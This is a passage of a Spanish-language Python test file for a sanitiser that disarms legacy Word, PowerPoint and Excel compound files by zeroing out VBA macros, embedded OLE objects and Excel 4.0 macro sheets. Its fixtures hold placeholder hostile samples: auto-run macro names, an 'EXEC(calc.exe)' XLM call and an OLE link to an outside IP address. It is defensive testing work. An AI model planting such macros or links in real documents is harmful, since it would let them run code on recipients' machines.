    """Un fichero compuesto v3. raiz_hijos: [nombre]; almacenes: {nombre: [hijos]}; los que no son almacén son flujos con contenido en FLUJOS."""
    nombres = ["Root Entry"] + [n for n in FLUJOS_Y_ALMACENES]
    indice = {n: i for i, n in enumerate(nombres)}

    def enlazar(hijos):  # los hermanos, en lista: cada uno a la derecha del anterior
        for a, b in zip(hijos, hijos[1:]):
            derecha[indice[a]] = indice[b]
        return indice[hijos[0]] if hijos else 0xFFFFFFFF
    derecha = {}
    hijo = {0: enlazar(raiz_hijos)}
    for almacen, hijos in almacenes.items():
        hijo[indice[almacen]] = enlazar(hijos)
    pequenos = [n for n in nombres[1:] if n in FLUJOS and len(FLUJOS[n]) < 4096]
    grandes = [n for n in nombres[1:] if n in FLUJOS and len(FLUJOS[n]) >= 4096]
    mini, minifat, inicio_mini = b"", [], {}
    for n in pequenos:
        trozos = -(-len(FLUJOS[n]) // 64)
        inicio_mini[n] = len(minifat)
        minifat += [len(minifat) + k + 1 for k in range(trozos - 1)] + [0xFFFFFFFE]
        mini += FLUJOS[n].ljust(trozos * 64, b"\0")
    sectores_dir = -(-len(nombres) // 4)
    sectores_mini = -(-len(mini) // 512)
    primero = 1 + sectores_dir + 1  # FAT, directorio, MiniFAT
    fat = [0xFFFFFFFD] + [1 + k + 1 for k in range(sectores_dir - 1)] + [0xFFFFFFFE] + [0xFFFFFFFE]
    fat += [primero + k + 1 for k in range(sectores_mini - 1)] + [0xFFFFFFFE]
    inicio_grande, cuerpo_grande = {}, b""
    for n in grandes:
        trozos = -(-len(FLUJOS[n]) // 512)
        inicio_grande[n] = len(fat)
        fat += [len(fat) + k + 1 for k in range(trozos - 1)] + [0xFFFFFFFE]
        cuerpo_grande += FLUJOS[n].ljust(trozos * 512, b"\0")
    fat = fat + [0xFFFFFFFF] * (128 - len(fat))
    entradas = b""
    for i, n in enumerate(nombres):
        tipo = 5 if i == 0 else (1 if n in almacenes else 2)
        inicio, tam = (primero, len(mini)) if i == 0 else (inicio_mini[n], len(FLUJOS[n])) if n in pequenos else (inicio_grande[n], len(FLUJOS[n])) if n in grandes else (0, 0)
        nom = n.encode("utf-16-le") + b"\0\0"
        entradas += nom.ljust(64, b"\0") + struct.pack("<HBBIII", len(nom), tipo, 1, 0xFFFFFFFF, derecha.get(i, 0xFFFFFFFF), hijo.get(i, 0xFFFFFFFF)) + b"\0" * 36 + struct.pack("<IQ", inicio, tam)
    entradas = entradas.ljust(sectores_dir * 512, b"\0")
    cabecera = (documentos.CFB + b"\0" * 16 + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + b"\0" * 6
                + struct.pack("<IIIIIIIII", 0, 1, 1, 0, 4096, 1 + sectores_dir, 1, 0xFFFFFFFE, 0) + struct.pack("<I", 0) + struct.pack("<I", 0xFFFFFFFF) * 108)
    return (cabecera + struct.pack("<128I", *fat) + entradas + struct.pack("<128I", *(minifat + [0xFFFFFFFF] * (128 - len(minifat))))
            + mini.ljust(sectores_mini * 512, b"\0") + cuerpo_grande)


FLUJOS = {"WordDocument": b"el texto del documento" * 10, "dir": b"proyecto VBA" * 20, "Modulo1": b"Sub AutoOpen() malo " * 300, "\x01Ole": b"vinculo a http://203.0.113.9/x"}
FLUJOS_Y_ALMACENES = ["WordDocument", "Macros", "VBA", "dir", "Modulo1", "ObjectPool", "_123", "\x01Ole"]
viejo = compuesto(["WordDocument", "Macros", "ObjectPool"], {"Macros": ["VBA"], "VBA": ["dir", "Modulo1"], "ObjectPool": ["_123"], "_123": ["\x01Ole"]})
vaciado, nombre_viejo, motivo_viejo = documentos.desarmar(viejo, "carta.doc")
assert nombre_viejo == "carta.doc" and len(vaciado) == len(viejo), motivo_viejo
assert motivo_viejo.startswith("documento antiguo: macros VBA vaciados en su sitio (2 flujos, ") and "objetos incrustados vaciados en su sitio (1 flujos" in motivo_viejo, motivo_viejo
c = documentos._Compuesto(vaciado)
contenido_de = lambda nombre: b"".join(vaciado[a:b] for a, b in c.tramos(next(i for i, e in enumerate(c.entradas) if e[0] == nombre)))
assert contenido_de("WordDocument") == FLUJOS["WordDocument"], "el texto no se toca"
assert not contenido_de("dir").strip(b"\0") and not contenido_de("Modulo1").strip(b"\0") and not contenido_de("\x01Ole").strip(b"\0"), "macros y objeto, a ceros"
assert b"AutoOpen" not in vaciado and b"203.0.113.9" not in vaciado and FLUJOS["WordDocument"] in vaciado
# Sin macros ni objetos (un .msi, un documento cifrado): no se toca; roto: no se toca y se dice
assert documentos.desarmar(compuesto(["WordDocument"], {}), "x.doc")[0] is None
roto = documentos.desarmar(documentos.CFB + b"\0" * 100, "x.doc")
assert roto[0] is None and "no se puede desarmar" in roto[2], roto

# 10. Un .ppt: el proyecto VBA y los objetos van dentro de «PowerPoint Document», en registros ExOleObjStg (uno comprimido y otro no), detrás de un
# contenedor. Pasan a ser el compuesto vacío, del mismo largo; lo demás del flujo no se toca. El flujo es grande, así que va en sectores normales
import zlib


def registro(version, tipo, datos):
    return struct.pack("<HHI", version, tipo, len(datos)) + datos


import hashlib
secreto = b"Sub Auto_Open() malo " + b"".join(hashlib.sha256(bytes([i])).digest() for i in range(64))  # que no se comprima: tiene que caber el vacío
comprimido = registro(0x10, 0x1011, struct.pack("<I", len(secreto)) + zlib.compress(secreto))
plano = registro(0x00, 0x1011, b"objeto incrustado con un exploit " * 100)
texto_ppt = registro(0x0F, 0x03E8, registro(0x00, 0x0FA0, b"texto de la diapositiva" * 3)) + comprimido + plano + b"\0" * 2000
FLUJOS = {"PowerPoint Document": texto_ppt, "Current User": b"usuario"}
FLUJOS_Y_ALMACENES = ["PowerPoint Document", "Current User"]
ppt = compuesto(["PowerPoint Document", "Current User"], {})
sin_ppt, _, motivo_ppt = documentos.desarmar(ppt, "x.ppt")
assert sin_ppt is not None and len(sin_ppt) == len(ppt) and "proyecto VBA y objetos incrustados de la presentación cambiados por uno vacío (2 registros" in motivo_ppt, motivo_ppt
c = documentos._Compuesto(sin_ppt)
flujo_ppt = documentos._flujo(c, "powerpoint document")[1]
assert len(flujo_ppt) == len(texto_ppt) and b"texto de la diapositiva" * 3 in flujo_ppt and b"exploit" not in flujo_ppt, "solo cambian los objetos"
inicio = flujo_ppt.index(struct.pack("<HHI", 0x10, 0x1011, len(comprimido) - 8)) + 8
assert zlib.decompressobj().decompress(flujo_ppt[inicio + 4:]) == documentos.OLE_VACIO, "el comprimido, un compuesto vacío"
assert documentos.desarmar(sin_ppt, "x.ppt")[0] is None, "ya desarmado, no se vuelve a tocar"

# 11. Un .xls con una hoja de macros de Excel 4.0: su BoundSheet8 y su BOF pasan a ser de hoja normal; las celdas se quedan. Con FILEPASS (contraseña), no se mira
def biff(tipo, datos):
    return struct.pack("<HH", tipo, len(datos)) + datos


libro = (biff(0x0809, struct.pack("<HH", 0x0600, 0x0005) + b"\0" * 12) + biff(0x0085, struct.pack("<IBB", 0, 2, 1) + b"\x05\x00Macro")
         + biff(0x000A, b"") + biff(0x0809, struct.pack("<HH", 0x0600, 0x0040) + b"\0" * 12) + biff(0x0006, b"EXEC(calc.exe)") + biff(0x000A, b"")) * 1
FLUJOS = {"Workbook": libro.ljust(4096, b"\0"), "Nota": b"x"}  # con algún flujo pequeño: compuesto() lo da por hecho
FLUJOS_Y_ALMACENES = ["Workbook", "Nota"]
xls = compuesto(["Workbook", "Nota"], {})
sin_xlm_viejo, _, motivo_xls = documentos.desarmar(xls, "x.xls")
assert sin_xlm_viejo is not None and "macros de Excel 4.0 desactivadas (1 hojas de macros pasan a hojas normales)" in motivo_xls, motivo_xls
flujo_xls = documentos._flujo(documentos._Compuesto(sin_xlm_viejo), "workbook")[1]
assert struct.pack("<IBB", 0, 2, 0) + b"\x05\x00Macro" in flujo_xls and struct.pack("<HH", 0x0600, 0x0010) in flujo_xls and struct.pack("<HH", 0x0600, 0x0040) not in flujo_xls
assert b"EXEC(calc.exe)" in flujo_xls and documentos.desarmar(sin_xlm_viejo, "x.xls")[0] is None
FLUJOS = {"Workbook": (biff(0x0809, struct.pack("<HH", 0x0600, 0x0005) + b"\0" * 12) + biff(0x002F, b"\1\0") + libro[20:]).ljust(4096, b"\0"), "Nota": b"x"}
cifrado_xls = documentos.desarmar(compuesto(["Workbook", "Nota"], {}), "x.xls")
assert cifrado_xls[0] is None and "libro con contraseña: sus hojas no se miran" in cifrado_xls[2], cifrado_xls

print("OK")
